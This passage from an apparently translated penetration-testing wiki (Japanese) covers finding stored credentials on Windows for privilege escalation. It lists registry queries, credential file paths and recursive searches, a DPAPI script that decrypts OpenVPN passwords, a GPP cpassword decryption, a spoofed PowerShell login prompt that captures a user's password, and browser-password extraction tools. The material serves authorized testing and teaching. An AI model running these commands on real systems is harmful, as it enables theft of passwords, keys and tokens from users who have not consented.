一部の Java サーバープラグインは、サーバーの `plugins` ディレクトリに JAR アーカイブとして配置されます。読み取り可能なカスタムプラグインには、サービス認証情報が埋め込まれた構成やバイトコードが含まれている場合があります。権限がある場合に限ってアーカイブを調査し、復元した秘密情報を通常の列挙結果に出力しないでください。プラグインのパスだけでは秘密情報の存在は証明できません。また、復元したサービスパスワードでより高い権限を得られるのは、そのパスワードがより高い権限を持つアカウントでも有効な場合に限られます。関連ファイルの ACL を確認し、使い回されている認証情報をそれぞれ別の秘密情報に置き換えてください。ディレクトリ構成については[PaperMCのプラグインインストールガイド](https://docs.papermc.io/paper/adding-plugins/)を、アーカイブの内容については[OracleのJARドキュメント](https://docs.oracle.com/javase/8/docs/technotes/guides/jar/index.html)を参照してください。

### <span class="translation-source-anchor" id="openfire-embedded-database-credentials"></span>Openfireの組み込みデータベースの認証情報

組み込みデータベースを使用するOpenfireのインストールでは、`openfire.script`が`Openfire\embedded-db`の下に置かれている場合があります。現在のアカウントで読み取れる場合は、`OFUSER`のレコードと`passwordKey`プロパティをあわせて確認してください。Openfireの[ユーザープロバイダーに関するドキュメント](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/openfire/user/DefaultUserProvider.html)によると、パスワードは平文で保存するか、そのプロパティに保持されたキーで暗号化して保存できます。復元したパスワードが権限昇格につながるのは、より高い権限を持つIDで現在も有効な場合に限られます。ファイル名だけでは、読み取り権限も認証情報の使い回しも証明できません。このパスはインベントリ調査の手がかりです。通常の列挙結果にはデータベースの内容や認証情報を含めないでください。

別のファイルである`Openfire\conf\openfire.xml`からは、外部データベースを使用している場合でも、管理コンソールに設定されたポートとバインドインターフェースが判明することがあります。Openfireは通常、管理コンソールをループバックにバインドします。それでも、リスナーが稼働していれば、ローカルアカウントからそのアドレスに接続できます。実際のリスナー、許可された管理者ロール、プラグインのアップロードポリシー、OpenfireのサービスIDをあわせて確認してください。プラグインをインストールできる管理者は、サービスのコンテキストでプラグインコードを実行させることができます。サービスがLocalSystemとして実行されている場合、高い権限で実行される可能性があります。アカウントのパスワードが一致することや、設定ファイルのパスを読み取れることだけでは、管理コンソールへのアクセスやコード実行が可能だとは証明できません。ベンダーの[インストールおよびプラグイン管理ガイド](https://download.igniterealtime.org/openfire/docs/latest/documentation/install-guide.html)と [プラグインアップロードAPIプロパティ](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/admin/servlet/PluginServlet.html)を参照してください。

### <span class="translation-source-anchor" id="forensic-management-server-configuration"></span>フォレンジック管理サーバーの設定

Velociraptorのサーバー設定ファイル（一般に`server.config.yaml`という名前）には、内部CAの`CA.private_key`が含まれていることがあります。権限の低いユーザーがそのキーを読み取れる場合、APIクライアント証明書を発行できる可能性があります。これが高い権限につながるかどうかは、サーバーのユーザーロール、APIへの到達可能性、そしてサーバーまたは対象エージェントが実行されるIDによって異なります。クライアント設定には別の情報が含まれています。クライアント設定が見つかっただけでは、サーバーCAへのアクセスが可能だとは言えません。CAの秘密鍵をオフラインで保管する環境もあるため、サーバー設定ファイルを読み取れても、署名鍵が含まれていない場合があります。

Windowsサーバーでは、インストールディレクトリにある**server**設定ファイルと、保護されたバックアップコピーのACLを確認してください。場所の一例は`%ProgramFiles%\VelociraptorServer\server.config.yaml`です。異なる場合は、サービスに設定されているパスを使用してください。現在のIDでファイルを読み取れることと、`CA.private_key`が実際に含まれていることを確認してください。ログや列挙結果に秘密鍵を出力しないでください。ベンダーの`config api_client`ワークフローでは、CAキーを使ってクライアント証明書を発行しますが、有効なサーバー側ロールも必要です。ロールの作成や変更には、データストアへの書き込みアクセスまたは再起動が必要になる場合があります。既存の特権付きサーバーIDがあれば、そうした書き込みができない場合でも経路となる可能性があります。実行権限を持つAPIクエリは、該当するサーバーまたはエージェントのコンテキストで実行されるため、高い特権を持つ場合があります。

サーバー構成とバックアップは厳格なACLで保護し、可能であればCA署名キーをオフラインで保管し、APIロールとリスナーへのアクセスを制限してください。[Velociraptor APIのドキュメント](https://docs.velociraptor.app/docs/server_automation/server_api/)と[セキュリティ構成のガイダンス](https://docs.velociraptor.app/docs/deployment/security/)を参照してください。

### <span class="translation-source-anchor" id="putty-creds"></span>PuTTYの認証情報

```bash
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s | findstr "HKEY_CURRENT_USER HostName PortNumber UserName PublicKeyFile PortForwardings ConnectionSharing ProxyPassword ProxyUsername" #Check the values saved in each session, user/password could be there
```

Solar-PuTTYは独立したセッションマネージャーです。暗号化されたネイティブストアは`%APPDATA%\SolarWinds\FreeTools\Solar-PuTTY\data.dat`にある可能性があります。一方、エクスポートされたセッションのバックアップは`sessions-backup.dat`という名前で、別の場所に保存されている場合があります。[SolarWindsのエクスポートガイド](https://thwack.solarwinds.com/discussion/comment/115591)によると、エクスポートデータはパスワードで暗号化されており、セッション、キー、スクリプト、タグ、関連付けが含まれることがあります。同社の[サポートフォーラム](https://thwack.solarwinds.com/discussion/4520/saved-session-lost)では、ネイティブストアの場所が特定されています。まずファイルのアクセス許可とパスを確認してください。いずれかのファイルが見つかっても、パスワードが判明するわけではなく、保存された認証情報が現在も有効であることや、より高い権限を持つことが証明されるわけでもありません。

### <span class="translation-source-anchor" id="putty-ssh-host-keys"></span>PuTTYのSSHホストキー

```
reg query HKCU\Software\SimonTatham\PuTTY\SshHostKeys\
```

### <span class="translation-source-anchor" id="ssh-keys-in-registry"></span>レジストリ内のSSHキー

SSH秘密鍵はレジストリキー`HKCU\Software\OpenSSH\Agent\Keys`内に保存されることがあるため、そこに何か有用なものがないか確認してください。

```bash
reg query 'HKEY_CURRENT_USER\Software\OpenSSH\Agent\Keys'
```

そのパス内にエントリがあれば、おそらく保存されたSSHキーです。暗号化されて保存されていますが、[https://github.com/ropnop/windows_sshagent_extract](https://github.com/ropnop/windows_sshagent_extract)を使えば簡単に復号できます。\
この手法についての詳細はこちら：[https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)<sup>[[37]](#references)</sup>

`ssh-agent`サービスが実行されておらず、起動時に自動で開始するようにしたい場合は、次を実行します。

```bash
Get-Service ssh-agent | Set-Service -StartupType Automatic -PassThru | Start-Service
```

> [!TIP]
> この手法はもう有効ではないようです。SSHキーを作成し、`ssh-add`で追加してから、SSHでマシンにログインしてみました。レジストリのHKCU\Software\OpenSSH\Agent\Keysは存在せず、procmonでも、公開鍵認証中に`dpapi.dll`が使われた形跡は確認できませんでした。

### <span class="translation-source-anchor" id="unattended-files"></span>無人インストール用ファイル

```
C:\Windows\sysprep\sysprep.xml
C:\Windows\sysprep\sysprep.inf
C:\Windows\sysprep.inf
C:\Windows\Panther\Unattended.xml
C:\Windows\Panther\Unattend.xml
C:\Windows\Panther\Unattend\Unattend.xml
C:\Windows\Panther\Unattend\Unattended.xml
C:\Windows\System32\Sysprep\unattend.xml
C:\Windows\System32\Sysprep\unattended.xml
C:\unattend.txt
C:\unattend.inf
dir /s *sysprep.inf *sysprep.xml *unattended.xml *unattend.xml *unattend.txt 2>nul
```

これらのファイルは、**metasploit**を使って検索することもできます：_post/windows/gather/enum_unattend_

内容の例：

```xml
<component name="Microsoft-Windows-Shell-Setup" publicKeyToken="31bf3856ad364e35" language="neutral" versionScope="nonSxS" processorArchitecture="amd64">
    <AutoLogon>
     <Password>U2VjcmV0U2VjdXJlUGFzc3dvcmQxMjM0Kgo==</Password>
     <Enabled>true</Enabled>
     <Username>Administrateur</Username>
    </AutoLogon>

    <UserAccounts>
     <LocalAccounts>
      <LocalAccount wcm:action="add">
       <Password>*SENSITIVE*DATA*DELETED*</Password>
       <Group>administrators;users</Group>
       <Name>Administrateur</Name>
      </LocalAccount>
     </LocalAccounts>
    </UserAccounts>
```

### <span class="translation-source-anchor" id="sam--system-backups"></span>SAMおよびSYSTEMのバックアップ

```bash
# Usually %SYSTEMROOT% = C:\Windows
%SYSTEMROOT%\repair\SAM
%SYSTEMROOT%\System32\config\RegBack\SAM
%SYSTEMROOT%\System32\config\SAM
%SYSTEMROOT%\repair\system
%SYSTEMROOT%\System32\config\SYSTEM
%SYSTEMROOT%\System32\config\RegBack\system
```

読み取り可能なWindows Imaging（`.wim`）バックアップファイルには、オフラインの`SAM`、`SECURITY`、`SYSTEM`ハイブが含まれていることもあります。まず、ローカルからアクセス可能なバックアップまたはイメージのディレクトリを確認し、イメージから何かを抽出する前に**メンバー名**を調べてください。`.wim`というファイル名だけではハイブが露出している証拠にはなりません。また、一般的な`install.wim`、`boot.wim`、リカバリーイメージは、誤検知につながることがよくあります。SMB共有は独立したアクセス経路であり、その共有が調査対象に含まれる場合にのみ確認してください。Microsoftの[Windowsイメージに関するガイダンス](https://learn.microsoft.com/en-us/windows-hardware/manufacture/desktop/work-with-windows-images)と[レジストリハイブファイルのリファレンス](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-hives)を参照してください。

### <span class="translation-source-anchor" id="cloud-credentials"></span>クラウド認証情報

```bash
#From user home
.aws\credentials
AppData\Roaming\gcloud\credentials.db
AppData\Roaming\gcloud\legacy_credentials
AppData\Roaming\gcloud\access_tokens.db
.azure\accessTokens.json
.azure\azureProfile.json
```

### <span class="translation-source-anchor" id="mcafee-sitelistxml"></span>McAfee サイトリスト.xml

**SiteList.xml**というファイルを検索します

### <span class="translation-source-anchor" id="cached-gpp-password"></span>キャッシュされたGPPパスワード

以前は、グループポリシーの基本設定（GPP）を使用して、複数のマシンにカスタムのローカル管理者アカウントを展開できる機能がありました。しかし、この方法には重大なセキュリティ上の欠陥がありました。まず、SYSVOLにXMLファイルとして保存されたグループポリシーオブジェクト（GPO）は、ドメイン内のすべてのユーザーがアクセスできました。次に、公開されている既定のキーを使用しAES256で暗号化されたGPP内のパスワードは、認証済みのユーザーであれば誰でも復号できました。これにより、ユーザーがより高い権限を取得するおそれがあり、深刻なリスクとなっていました。

このリスクを軽減するため、空でない「cpassword」フィールドを含む、ローカルにキャッシュされたGPPファイルを検索する機能が開発されました。このようなファイルが見つかると、その機能はパスワードを復号し、カスタムのPowerShellオブジェクトを返します。このオブジェクトには、GPPとファイルの場所に関する詳細が含まれており、このセキュリティ上の脆弱性の特定と修正に役立ちます。

次のファイルを`C:\ProgramData\Microsoft\Group Policy\history`、または _**C:\Documents と Settings\All Users\Application Data\Microsoft\Group Policy\history**（Windows Vistaより前）_ で検索します:

- Groups.xml
- Services.xml
- Scheduledtasks.xml
- DataSources.xml
- Printers.xml
- Drives.xml

**cPasswordを復号するには:**

```bash
#To decrypt these passwords you can decrypt it using
gpp-decrypt j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw
```

パスワードを取得するにはcrackmapexecを使用します:

```bash
crackmapexec smb 10.10.10.10 -u username -p pwd -M gpp_autologin
```

### <span class="translation-source-anchor" id="iis-web-config"></span>IIS Web設定

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config
type C:\Windows\Microsoft.NET\Framework644.0.30319\Config\web.config | findstr connectionString
C:\inetpub\wwwroot\web.config
```

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
Get-Childitem –Path C:\xampp\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

認証情報を含むweb.configの例:

```xml
<authentication mode="Forms">
    <forms name="login" loginUrl="/admin">
        <credentials passwordFormat = "Clear">
            <user name="Administrator" password="SuperAdminPassword" />
        </credentials>
    </forms>
</authentication>
```

### <span class="translation-source-anchor" id="backup-archives-in-an-iis-webroot"></span>IISのWebルートにあるバックアップアーカイブ

公開対象のWebルートに直接置かれた古いZIPバックアップから、以前の設定ファイルや再利用可能な認証情報が漏えいする可能性があります。漏えいとして扱う前に、サイトに設定された物理パスと、アーカイブにHTTP経由で実際にアクセスできるかどうかを確認してください。既定の`C:\inetpub\wwwroot`パスは候補の一つにすぎません。簡単なローカルインベントリで、アーカイブを開かずにファイル名とサイズを一覧表示できます:

```powershell
Get-ChildItem -LiteralPath 'C:\inetpub\wwwroot' -File -Filter '*.zip' -ErrorAction SilentlyContinue |
  Where-Object Name -Match 'backup' | Select-Object Name, Length
```

アーカイブの名前だけでは、秘密情報が含まれていることも、取得した認証情報によってより高い権限が得られることも証明できません。

### <span class="translation-source-anchor" id="openvpn-credentials"></span>OpenVPN認証情報

```csharp
Add-Type -AssemblyName System.Security
$keys = Get-ChildItem "HKCU:\Software\OpenVPN-GUI\configs"
$items = $keys | ForEach-Object {Get-ItemProperty $_.PsPath}

foreach ($item in $items)
{
  $encryptedbytes=$item.'auth-data'
  $entropy=$item.'entropy'
  $entropy=$entropy[0..(($entropy.Length)-2)]

  $decryptedbytes = [System.Security.Cryptography.ProtectedData]::Unprotect(
    $encryptedBytes,
    $entropy,
    [System.Security.Cryptography.DataProtectionScope]::CurrentUser)

  Write-Host ([System.Text.Encoding]::Unicode.GetString($decryptedbytes))
}
```

### <span class="translation-source-anchor" id="logs"></span>ログ

```bash
# IIS
C:\inetpub\logs\LogFiles\*

#Apache
Get-Childitem –Path C:\ -Include access.log,error.log -File -Recurse -ErrorAction SilentlyContinue
```

### <span class="translation-source-anchor" id="ask-for-credentials"></span>認証情報を求める

必要だと考える場合は、いつでも**ユーザーに自分自身の認証情報、または別のユーザーの認証情報を入力するよう求める**ことができます（ただし、クライアントに直接**認証情報**を**尋ねる**のは非常に**危険**です）。

```bash
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\'+[Environment]::UserName,[Environment]::UserDomainName); $cred.getnetworkcredential().password
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\\'+'anotherusername',[Environment]::UserDomainName); $cred.getnetworkcredential().password

#Get plaintext
$cred.GetNetworkCredential() | fl
```

### <span class="translation-source-anchor" id="possible-filenames-containing-credentials"></span>**認証情報が含まれている可能性のあるファイル名**

以前に**平文**または**Base64**形式の**パスワード**が含まれていた既知のファイル

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
*.psafe3
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

#### <span class="translation-source-anchor" id="filename-list-variant-without-the-password-safe-extension"></span>Password Safe拡張子を含まないファイル名リストのバリエーション

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

Password Safe v3のデータベースでは、通常`.psafe3`拡張子が使われます。一致するファイル名は、暗号化された保管庫の候補として扱ってください。ファイルが存在しても、読み取りやロック解除ができること、または保存された認証情報を使用できることの証明にはなりません。このようなファイルの保存場所を確認する際は、アクセス可能なユーザープロファイルと、設定済みのファイル共有ルートを調べてください。

読み取り可能なKeePassの`.kdbx`も、暗号化された保管庫の手掛かりにすぎません。ロックを解除するには、実際のマスターパスワードと、設定されているキーファイルやアカウント要素が必要です。認可されたレビューでエントリにLM:NTハッシュのペアが見つかった場合は、[パス・ザ・ハッシュ](../ntlm/README.md#pass-the-hash)を検討する前に、記載されたアカウントと、NTハッシュが現在も有効で対象のNTLMサービスで受け入れられるかどうかを確認してください。保管庫のエントリだけでAdministratorやSYSTEMの権限が得られるわけではありません。リモートサービスへのアクセス、アカウント権限、および別途必要となるサービス実行の手順も満たす必要があります。インベントリには保管庫のパスと読み取り可否を記録し、データベースや保存された認証情報を出力しないでください。

提案されたファイルをすべて検索します。

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == *.psafe3 == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

#### <span class="translation-source-anchor" id="search-command-variant-without-the-password-safe-extension"></span>Password Safe拡張子を含まない検索コマンドのバリエーション

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

```
Get-Childitem –Path C:\ -Include *unattend*,*sysprep* -File -Recurse -ErrorAction SilentlyContinue | where {($_.Name -like "*.xml" -or $_.Name -like "*.txt" -or $_.Name -like "*.ini")}
```

### <span class="translation-source-anchor" id="credentials-in-the-recyclebin"></span>ごみ箱内の認証情報

ごみ箱の中に認証情報がないか確認してください

アクセス可能なごみ箱の項目を調べ、名前に認証情報と明記されたファイルだけでなく、削除されたバックアップや構成アーカイブも確認してください。有用な`.7z`、`.zip`、または`.rar`形式のバックアップは、数か月前のもので、一般的なファイル名が付いている場合があります。Windowsは、元のパスと削除時刻を`$I`レコードに、削除されたファイルを対応する`$R`エントリに保存します。アーカイブを開く前にメタデータと、現在のユーザーが読み取り可能かどうかを確認してください。表示される内容はボリューム、ユーザーSID、ファイル権限によって異なるため、一覧が空でも、復元可能なバックアップが存在しないとは限りません。アーカイブ名は確認候補として扱い、有効な秘密情報が含まれている証拠とは見なさないでください。

アクセス可能な削除済み`.pfx`ファイルも、**コード署名**の手掛かりになる場合があります。アクセス可能な秘密鍵が含まれている場合、その鍵を使って変更した PowerShell スクリプトに署名できます。[PowerShell では、秘密鍵を含むコード署名証明書が必要です](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/set-authenticodesignature)、また、[AppLocker の発行元ルールでは、署名者の ID とルールの適用範囲が評価されます](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/understanding-the-publisher-rule-condition-in-applocker)。アカウントをまたいで実行するには、現在の ID で対象のスクリプトを変更できること、変更後の署名をそのスクリプトと対象アカウントに対して許可する有効なルールがあること、さらに実際にそのスクリプトを実行するスケジュール済みタスクまたはその他の高い特権を持つ実行主体が必要です。ファイル名が `.pfx` であること、証明書のサブジェクト、またはスクリプトが書き込み可能であることだけでは、この一連の条件が満たされているとは言えません。秘密鍵の内容を開いたりタスクを実行したりする前に、メタデータ、ACL、ポリシー、スケジュールされたコマンドを確認してください。

また、アクセス可能なメッセージングクライアントのプロファイルデータベース、メモ、受信ファイルも確認し、認証情報につながる手がかりがないか調べてください。BitLocker 回復キーのエクスポートは、HTML または TXT として保存されている場合があり、名前付きのバックアップアーカイブ内に含まれていることもあります。このようなデータから、古いバックアップを含む別の暗号化データボリュームにアクセスできる場合があります。アクセスが許可されている場合に限り、ボリュームとアーカイブを調べてください。バックアップに `NTDS.dit` が含まれる場合、オフラインでドメイン認証情報を復元するには、[バックアップと特権グループのワークフロー](../active-directory-methodology/privileged-groups-and-token-privileges.md)で説明されているように、対応する `SYSTEM` ハイブも必要です。ファイル名やロックされたボリュームだけでは、使用可能な回復キーやドメインバックアップが存在するとは言えません。

複数のプログラムに保存された**パスワードを復元する**には、次を使用できます：[http://www.nirsoft.net/password_recovery_tools.html](http://www.nirsoft.net/password_recovery_tools.html)

### <span class="translation-source-anchor" id="inside-the-registry"></span>レジストリ内

**認証情報が含まれている可能性があるその他のレジストリキー**

```bash
reg query "HKCU\Software\ORL\WinVNC3\Password"
reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s
reg query "HKCU\Software\TightVNC\Server"
reg query "HKCU\Software\OpenSSH\Agent\Key"
```

[**レジストリから OpenSSH キーを抽出します。**](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)

### <span class="translation-source-anchor" id="browsers-history"></span>ブラウザーの履歴

**Chrome または Firefox** のパスワードが保存されているデータベースを確認してください。\
**Chrome、Edge、または Firefox** のパスワードが保存されているデータベースを確認してください。\
ブラウザーの履歴、ブックマーク、お気に入りも確認してください。**パスワードが**そこに保存されている可能性があります。

現在のユーザーの標準的な Edge の **Default** プロファイルでは、`Login Data` は `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default` にあり、`Local State` はその親ディレクトリである `User Data` にあります。[Microsoft は既定のプロファイルの場所を説明しています](https://learn.microsoft.com/en-us/deployedge/edge-learnmore-create-user-directory-vars)。別のプロファイルや `UserDataDir` ポリシーによって、場所が変更されている場合があります。ファイルが存在することは、認証情報ストアを示す手がかりにすぎません。ファイルを読み取れること、該当ユーザーの DPAPI コンテキストまたはその他の許可された鍵素材を利用できること、保存されたログイン情報がより高い特権を持つアカウントに属するかどうかを確認してください。パスだけを列挙する場合、データベースを開いたり、復号したパスワードを表示したりする必要はありません。

Firefox については、[Mozilla の説明によると](https://support.mozilla.org/en-US/kb/recovering-important-data-from-an-old-profile)、プロファイル内の `key4.db` と `logins.json` が、それぞれ対になる鍵ファイルと暗号化されたログイン情報ファイルです。これらのファイルが存在することは手がかりにすぎません。両方のファイルを読み取れるか、保存されたエントリがあるか、Primary Password によって鍵が保護されているかを確認してから、認証情報を使用できると判断してください。復元した認証情報がドメインアカウントに属する場合は、そのアカウントに有効なグループ制御権限があるかどうかと、そのグループが持つ[LAPS パスワードの読み取り権限または復号権限](../active-directory-methodology/laps.md)を個別に確認してください。ブラウザーの痕跡だけでは、管理者権限への経路があるとは言えません。

ブラウザーからパスワードを抽出するツール：

- Mimikatz: `dpapi::chrome`
- [**SharpWeb**](https://github.com/djhohnstein/SharpWeb)
- [**SharpChromium**](https://github.com/djhohnstein/SharpChromium)
- [**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI)

### <span class="translation-source-anchor" id="com-dll-overwriting"></span>**COM DLL の上書き**

**コンポーネント オブジェクト モデル（COM）** は、異なる言語で作成されたソフトウェアコンポーネント間の**相互通信**を可能にする、Windows オペレーティングシステムに組み込まれた技術です。各 COM コンポーネントは**クラス ID（CLSID）によって識別され**、各コンポーネントは、インターフェイス ID（IID）によって識別される1つ以上のインターフェイスを通じて機能を公開します。

COM クラスとインターフェイスは、それぞれレジストリの **HKEY\CLASSES\ROOT\CLSID** と **HKEY\CLASSES\ROOT\Interface** の下に定義されています。このレジストリは、**HKEY\LOCAL\MACHINE\Software\Classes** + **HKEY\CURRENT\USER\Software\Classes** = **HKEY\CLASSES\ROOT.** をマージして作成されます。

このレジストリ内の CLSID の下には、子レジストリ**InProcServer32**があります。このレジストリには、**既定値**として**DLL**へのパスが設定されており、**ThreadingModel**という値には**Apartment**（シングルスレッド）、**Free**（マルチスレッド）、**Both**（シングルまたはマルチ）、または**Neutral**（スレッドニュートラル）を指定できます。

![ブラウザーの履歴 - COM DLL の上書き：このレジストリ内の CLSID の下には、子レジストリ InProcServer32 があります。このレジストリには、DLL へのパスを示す既定値と、値...](<../../images/image (729).png>)

基本的に、実行される**DLLを上書き**できれば、そのDLLが別のユーザーによって実行される場合に**権限を昇格**できます。

攻撃者が永続化の手段として COM ハイジャックをどのように利用するかは、こちらをご覧ください：


{{#ref}}
com-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="generic-password-search-in-files-and-registry"></span>**ファイルとレジストリ内の一般的なパスワードを検索**

**ファイルの内容を検索**

```bash
cd C:\ & findstr /SI /M "password" *.xml *.ini *.txt
findstr /si password *.xml *.ini *.txt *.config
findstr /spin "password" *.*
```

**特定のファイル名を持つファイルを検索**

```bash
dir /S /B *pass*.txt == *pass*.xml == *pass*.ini == *cred* == *vnc* == *.config*
where /R C:\ user.txt
where /R C:\ *.ini
```

**レジストリ内のキー名とパスワードを検索**

```bash
REG QUERY HKLM /F "password" /t REG_SZ /S /K
REG QUERY HKCU /F "password" /t REG_SZ /S /K
REG QUERY HKLM /F "password" /t REG_SZ /S /d
REG QUERY HKCU /F "password" /t REG_SZ /S /d
```

### <span class="translation-source-anchor" id="tools-that-search-for-passwords"></span>パスワードを検索するツール

[**MSF-Credentials Plugin**](https://github.com/carlospolop/MSF-Credentials)は**msf の**プラグインです。被害者のシステム内で、認証情報を検索するすべての Metasploit POST モジュールを**自動的に実行する**ために作成しました。\
[**Winpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite)は、このページで紹介されている、パスワードを含むすべてのファイルを自動的に検索します。\
[**Lazagne**](https://github.com/AlessandroZ/LaZagne)は、システムからパスワードを抽出するための優れたツールです。

[**SessionGopher**](https://github.com/Arvanaghi/SessionGopher)は、データを平文で保存する複数のツール（PuTTY、WinSCP、FileZilla、SuperPuTTY、RDP）の**セッション**、**ユーザー名**、**パスワード**を検索します。

```bash
Import-Module path\to\SessionGopher.ps1;
Invoke-SessionGopher -Thorough
Invoke-SessionGopher -AllDomain -o
Invoke-SessionGopher -AllDomain -u domain.com\adm-arvanaghi -p s3cr3tP@ss
```

## <span class="translation-source-anchor" id="leaked-handlers"></span>漏洩したハンドラー

SYSTEMとして実行されているプロセスが、**新しいプロセスを開く**（`OpenProcess()`）と想像してください。**フルアクセス**で開きます。同じプロセスが**新しいプロセスも作成し**（`CreateProcess()`）、**権限は低いものの、メインプロセスのすべてのオープンハンドルを継承させます**。\
その後、**権限の低いプロセスへのフルアクセス**があれば、`OpenProcess()`で作成された**特権プロセスへのオープンハンドル**を取得し、**シェルコードを注入**できます。\
[この脆弱性の**検出と悪用方法**について、こちらの例をご覧ください。](leaked-handle-exploitation.md)\
[プロセスやスレッドのオープンハンドルを、異なる権限レベル（フルアクセス以外も含む）で継承させてテスト・悪用する方法について、より詳しく説明した**こちらの別の投稿**をご覧ください](http://dronesec.pw/blog/2019/08/22/exploiting-leaked-process-and-thread-handles/)。

